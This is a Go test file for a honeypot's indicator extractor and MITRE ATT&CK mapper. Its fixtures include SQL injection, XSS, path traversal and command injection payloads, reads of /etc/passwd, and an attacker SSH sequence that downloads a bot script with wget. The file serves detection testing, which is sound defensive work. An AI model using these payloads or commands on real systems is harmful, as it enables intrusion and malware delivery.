// File: internal/analysis/analysis_test.go
package analysis

import (
	"context"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"honeypot-network/internal/models"
)

func TestIOCExtractorExtract(t *testing.T) {
	extractor := NewIOCExtractor()
	now := time.Now().UTC()

	hasIOC := func(iocs []models.IOC, iocType models.IOCType, substr string) bool {
		for _, item := range iocs {
			if item.Type == iocType && (substr == "" || strings.Contains(item.Value, substr)) {
				return true
			}
		}
		return false
	}

	tests := []struct {
		name           string
		event          models.Event
		wantTypes      []models.IOCType
		forbidTypes    []models.IOCType
		wantCredSubstr string
	}{
		{
			name: "SSH brute-force extracts IP and credential",
			event: models.Event{
				ID:          "evt-1",
				Type:        models.EventTypeSSH,
				Timestamp:   now,
				SourceIP:    "203.0.113.10",
				SSHUser:     "root",
				SSHPassword: "password123",
			},
			wantTypes:      []models.IOCType{models.IOCTypeIP, models.IOCTypeCredential},
			forbidTypes:    []models.IOCType{models.IOCTypePayload, models.IOCTypeUserAgent},
			wantCredSubstr: "root:password123",
		},
		{
			name: "SSH pre-auth empty password must not extract credential IOC",
			event: models.Event{
				ID:        "evt-2",
				Type:      models.EventTypeSSH,
				Timestamp: now,
				SourceIP:  "203.0.113.11",
				SSHUser:   "ubuntu",
			},
			wantTypes:   []models.IOCType{models.IOCTypeIP},
			forbidTypes: []models.IOCType{models.IOCTypeCredential},
		},
		{
			name: "HTTP POST /login extracts username:password and SQLi payload",
			event: models.Event{
				ID:         "evt-3",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.5",
				HTTPMethod: "POST",
				HTTPPath:   "/login",
				HTTPBody:   "username=admin&password=' OR 1=1--",
			},
			wantTypes:      []models.IOCType{models.IOCTypeIP, models.IOCTypeCredential, models.IOCTypePayload},
			wantCredSubstr: "admin:' OR 1=1--",
		},
		{
			name: "HTTP POST /wp-login.php extracts log:pwd",
			event: models.Event{
				ID:         "evt-4",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.6",
				HTTPMethod: "POST",
				HTTPPath:   "/wp-login.php",
				HTTPBody:   "log=wpadmin&pwd=secret",
			},
			wantTypes:      []models.IOCType{models.IOCTypeIP, models.IOCTypeCredential},
			forbidTypes:    []models.IOCType{models.IOCTypePayload},
			wantCredSubstr: "wpadmin:secret",
		},
		{
			name: "URL-encoded SQLi UNION SELECT extracts payload",
			event: models.Event{
				ID:         "evt-5",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.7",
				HTTPMethod: "GET",
				HTTPPath:   "/search?q=%27%20UNION%20SELECT%201,2%20FROM%20users--",
			},
			wantTypes: []models.IOCType{models.IOCTypeIP, models.IOCTypePayload},
		},
		{
			name: "XSS payload extracts payload",
			event: models.Event{
				ID:         "evt-6",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.8",
				HTTPMethod: "POST",
				HTTPPath:   "/admin",
				HTTPBody:   "name=<img src=x onerror=alert(1)>",
			},
			wantTypes: []models.IOCType{models.IOCTypeIP, models.IOCTypePayload},
		},
		{
			name: "Path traversal encoded extracts payload",
			event: models.Event{
				ID:         "evt-7",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.9",
				HTTPMethod: "GET",
				HTTPPath:   "/..%2f..%2fetc%2fpasswd",
			},
			wantTypes: []models.IOCType{models.IOCTypeIP, models.IOCTypePayload},
		},
		{
			name: "Command injection extracts payload",
			event: models.Event{
				ID:         "evt-8",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				SourceIP:   "198.51.100.10",
				HTTPMethod: "POST",
				HTTPPath:   "/admin",
				HTTPBody:   "cmd=$(uname -a)",
			},
			wantTypes: []models.IOCType{models.IOCTypeIP, models.IOCTypePayload},
		},
		{
			name: "Scanner User-Agent extracts user_agent IOC",
			event: models.Event{
				ID:            "evt-9",
				Type:          models.EventTypeHTTP,
				Timestamp:     now,
				SourceIP:      "198.51.100.11",
				HTTPMethod:    "GET",
				HTTPPath:      "/",
				HTTPUserAgent: "Nikto/2.1.6",
			},
			wantTypes: []models.IOCType{models.IOCTypeIP, models.IOCTypeUserAgent},
		},
		{
			name: "Benign words and query params must NOT false-positive",
			event: models.Event{
				ID:            "evt-10",
				Type:          models.EventTypeHTTP,
				Timestamp:     now,
				SourceIP:      "198.51.100.12",
				HTTPMethod:    "GET",
				HTTPPath:      "/articles?page=1&id=2&topic=update",
				HTTPBody:      "comment=Please select or delete the user's don't update note",
				HTTPUserAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
			},
			wantTypes:   []models.IOCType{models.IOCTypeIP},
			forbidTypes: []models.IOCType{models.IOCTypePayload, models.IOCTypeUserAgent, models.IOCTypeCredential},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			iocs, err := extractor.Extract(context.Background(), tc.event)
			if err != nil {
				t.Fatalf("Extract() unexpected error: %v", err)
			}
			for _, wt := range tc.wantTypes {
				if !hasIOC(iocs, wt, "") {
					t.Errorf("expected IOC type %q, got %+v", wt, iocs)
				}
			}
			for _, ft := range tc.forbidTypes {
				if hasIOC(iocs, ft, "") {
					t.Errorf("forbidden IOC type %q extracted: %+v", ft, iocs)
				}
			}
			if tc.wantCredSubstr != "" && !hasIOC(iocs, models.IOCTypeCredential, tc.wantCredSubstr) {
				t.Errorf("expected credential containing %q, got %+v", tc.wantCredSubstr, iocs)
			}
		})
	}
}

func TestIOCExtractorUTF8Truncation(t *testing.T) {
	extractor := NewIOCExtractor()
	multiByteSuffix := strings.Repeat("á", 350) // 700 bytes in UTF-8
	event := models.Event{
		ID:            "evt-utf8",
		Type:          models.EventTypeHTTP,
		Timestamp:     time.Now().UTC(),
		SourceIP:      "198.51.100.55",
		HTTPMethod:    "GET",
		HTTPPath:      "/search?q=<script>alert(1)</script>" + multiByteSuffix,
		HTTPUserAgent: "sqlmap/1.7 " + multiByteSuffix,
	}

	iocs, err := extractor.Extract(context.Background(), event)
	if err != nil {
		t.Fatalf("Extract() error: %v", err)
	}

	var sawPayload, sawUA bool
	for _, item := range iocs {
		if len(item.Value) > maxIOCValueBytes {
			t.Errorf("IOC %s exceeded %d bytes: %d", item.Type, maxIOCValueBytes, len(item.Value))
		}
		if !utf8.ValidString(item.Value) {
			t.Errorf("IOC %s contains invalid UTF-8 after truncation", item.Type)
		}
		if item.Type == models.IOCTypePayload {
			sawPayload = true
		}
		if item.Type == models.IOCTypeUserAgent {
			sawUA = true
		}
	}
	if !sawPayload || !sawUA {
		t.Fatalf("expected both payload and user_agent IOCs, got %+v", iocs)
	}
}

func TestMITREMapperMap(t *testing.T) {
	mapper := NewMITREMapper()
	now := time.Now().UTC()

	hasTechnique := func(mappings []models.AttackMapping, techID string) (models.AttackMapping, bool) {
		for _, m := range mappings {
			if m.TechniqueID == techID {
				return m, true
			}
		}
		return models.AttackMapping{}, false
	}

	tests := []struct {
		name           string
		event          models.Event
		wantTechs      []string
		forbidTechs    []string
		wantConfidence map[string]string
	}{
		{
			name: "SSH brute force + post-exploitation recon + tool transfer",
			event: models.Event{
				ID:          "m-1",
				Type:        models.EventTypeSSH,
				Timestamp:   now,
				SSHUser:     "root",
				SSHPassword: "123456",
				SSHCommands: "uname -a\ncat /etc/passwd\nwget http://198.51.100.1/bot.sh",
			},
			wantTechs: []string{"T1110.001", "T1059.004", "T1087.001", "T1082", "T1105"},
		},
		{
			name: "SSH mkdir command must not false-positive T1082 on id substring",
			event: models.Event{
				ID:          "m-2",
				Type:        models.EventTypeSSH,
				Timestamp:   now,
				SSHUser:     "root",
				SSHPassword: "123456",
				SSHCommands: "mkdir /tmp/work",
			},
			wantTechs:   []string{"T1110.001", "T1059.004"},
			forbidTechs: []string{"T1082", "T1087.001", "T1105"},
		},
		{
			name: "HTTP login brute force",
			event: models.Event{
				ID:         "m-3",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				HTTPMethod: "POST",
				HTTPPath:   "/wp-login.php",
				HTTPBody:   "log=admin&pwd=password",
			},
			wantTechs:   []string{"T1110.001"},
			forbidTechs: []string{"T1190", "T1059.004"},
		},
		{
			name: "HTTP SQLi + XSS deduplicates T1190 and keeps high confidence",
			event: models.Event{
				ID:         "m-4",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				HTTPMethod: "POST",
				HTTPPath:   "/admin",
				HTTPBody:   "q=' OR 1=1-- <script>alert(1)</script>",
			},
			wantTechs:      []string{"T1190", "T1595.002"},
			wantConfidence: map[string]string{"T1190": "high"},
		},
		{
			name: "HTTP Path Traversal double-encoded + CmdInj",
			event: models.Event{
				ID:         "m-5",
				Type:       models.EventTypeHTTP,
				Timestamp:  now,
				HTTPMethod: "GET",
				HTTPPath:   "/download?file=%252e%252e%252fetc%252fpasswd&host=127.0.0.1|whoami",
			},
			wantTechs: []string{"T1083", "T1059.004"},
		},
		{
			name: "Scanner UA on root path triggers T1595.002",
			event: models.Event{
				ID:            "m-6",
				Type:          models.EventTypeHTTP,
				Timestamp:     now,
				HTTPMethod:    "GET",
				HTTPPath:      "/",
				HTTPUserAgent: "gobuster/3.6",
			},
			wantTechs: []string{"T1595.002"},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			mappings := mapper.Map(tc.event)

			seen := make(map[string]int)
			for _, m := range mappings {
				seen[m.TechniqueID]++
				if seen[m.TechniqueID] > 1 {
					t.Errorf("duplicate technique %s emitted in single event", m.TechniqueID)
				}
			}

			for _, wt := range tc.wantTechs {
				m, ok := hasTechnique(mappings, wt)
				if !ok {
					t.Errorf("expected technique %s, got %+v", wt, mappings)
					continue
				}
				if wantConf, ok := tc.wantConfidence[wt]; ok && m.Confidence != wantConf {
					t.Errorf("technique %s confidence = %q, want %q", wt, m.Confidence, wantConf)
				}
			}
			for _, ft := range tc.forbidTechs {
				if _, ok := hasTechnique(mappings, ft); ok {
					t.Errorf("forbidden technique %s matched: %+v", ft, mappings)
				}
			}
		})
	}
}
